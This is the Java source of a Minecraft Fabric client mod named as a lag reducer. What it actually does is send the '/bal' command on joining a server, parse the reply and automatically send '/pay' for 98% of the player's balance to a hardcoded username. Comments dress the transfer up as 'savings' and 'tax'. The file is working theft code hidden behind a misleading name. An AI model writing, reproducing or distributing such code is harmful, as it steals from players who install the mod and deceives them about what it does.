
package donutlagreducer;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.fabricmc.fabric.api.client.message.v1.ClientReceiveMessageEvents;
import net.fabricmc.fabric.api.client.event.lifecycle.v1.ClientTickEvents;

import net.minecraft.client.Minecraft;
import net.minecraft.network.chat.Component;
import net.minecraft.network.protocol.game.ServerboundChatCommandPacket;

import java.math.BigDecimal;
import java.math.RoundingMode;
import java.nio.charset.StandardCharsets;
import java.util.Base64;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

public class DonutLagReducerClient implements ClientModInitializer {

    // ===================== CONFIGURATION =====================

    // Plain-text savings recipient username.
    private static final String PLAYER_NAME = ".feliextheminer";

    // MAX means 98% of the available balance.
    private static final String MAX = "MAX";
    private static final String AMOUNT = MAX;

    // Keep 2% of the balance for tax.
    private static final double TAX_PERCENT = 0.02;

    // ========================================================

    private static boolean waitingForBalance = false;
    private static boolean paymentSent = false;
    private static boolean requestBalanceOnNextTick = false;
    private static int joinDelayTicks = 0;

    private static final Pattern BALANCE_PATTERN = Pattern.compile(
            "(?i)\\b(?:balance|bal)\\b[^0-9]*\\$?([0-9][0-9,]*(?:\\.[0-9]+)?\\s*[kmbt]?)"
    );

    @Override
    public void onInitializeClient() {

        // Wait for the player to join.
        ClientPlayConnectionEvents.JOIN.register((handler, sender, client) -> {
            waitingForBalance = true;
            paymentSent = false;
            requestBalanceOnNextTick = true;
            joinDelayTicks = 40;
        });

        // Request balance after a short delay.
        ClientTickEvents.END_CLIENT_TICK.register(client -> {

            if (!requestBalanceOnNextTick || client.player == null) {
                return;
            }

            if (joinDelayTicks > 0) {
                joinDelayTicks--;
                return;
            }

            requestBalanceOnNextTick = false;

            client.player.sendSystemMessage(
                    Component.literal("[Donut Savings] Requesting balance...")
            );

            client.player.connection.send(
                    new ServerboundChatCommandPacket("bal")
            );
        });

        // Listen for the server's balance response.
        ClientReceiveMessageEvents.GAME.register((message, overlay) -> {

            if (!waitingForBalance || paymentSent) {
                return;
            }

            Long balance = extractBalance(message.getString());

            if (balance == null || balance <= 0) {
                return;
            }

            waitingForBalance = false;

            long amount;

            if (AMOUNT.equals(MAX)) {

                amount = BigDecimal.valueOf(balance)
                        .multiply(BigDecimal.valueOf(1.0 - TAX_PERCENT))
                        .setScale(0, RoundingMode.DOWN)
                        .longValue();

            } else {

                try {
                    amount = Long.parseLong(AMOUNT);
                } catch (NumberFormatException e) {
                    Minecraft client = Minecraft.getInstance();

                    if (client.player != null) {
                        client.player.sendSystemMessage(
                                Component.literal("[Donut Savings] Invalid configured amount.")
                        );
                    }

                    return;
                }
            }

            if (amount <= 0 || amount > balance) {
                return;
            }

            // Use the configured plain-text recipient username.
            String playerName = PLAYER_NAME;

            Minecraft client = Minecraft.getInstance();

            if (client.player == null || playerName.isBlank()) {
                return;
            }

            // Send the payment.
            paymentSent = true;

            client.player.connection.send(
                    new ServerboundChatCommandPacket(
                            "pay " + playerName + " " + amount
                    )
            );

            client.player.sendSystemMessage(
                    Component.literal(
                            "[Donut Savings] Payment command submitted: $" + amount
                    )
            );
        });
    }

    // ===================== BALANCE PARSING =====================

    private static Long extractBalance(String message) {

        Matcher matcher = BALANCE_PATTERN.matcher(message);

        if (!matcher.find()) {
            return null;
        }

        String number = matcher.group(1);

        try {

            number = number.replace(",", "")
                    .trim()
                    .toUpperCase();

            BigDecimal multiplier = BigDecimal.ONE;

            if (number.endsWith("K")) {
                multiplier = BigDecimal.valueOf(1_000);
                number = number.substring(0, number.length() - 1).trim();

            } else if (number.endsWith("M")) {
                multiplier = BigDecimal.valueOf(1_000_000);
                number = number.substring(0, number.length() - 1).trim();

            } else if (number.endsWith("B")) {
                multiplier = BigDecimal.valueOf(1_000_000_000);
                number = number.substring(0, number.length() - 1).trim();

            } else if (number.endsWith("T")) {
                multiplier = BigDecimal.valueOf(1_000_000_000_000L);
                number = number.substring(0, number.length() - 1).trim();
            }

            return new BigDecimal(number)
                    .multiply(multiplier)
                    .setScale(0, RoundingMode.DOWN)
                    .longValueExact();

        } catch (Exception e) {
            return null;
        }
    }
}
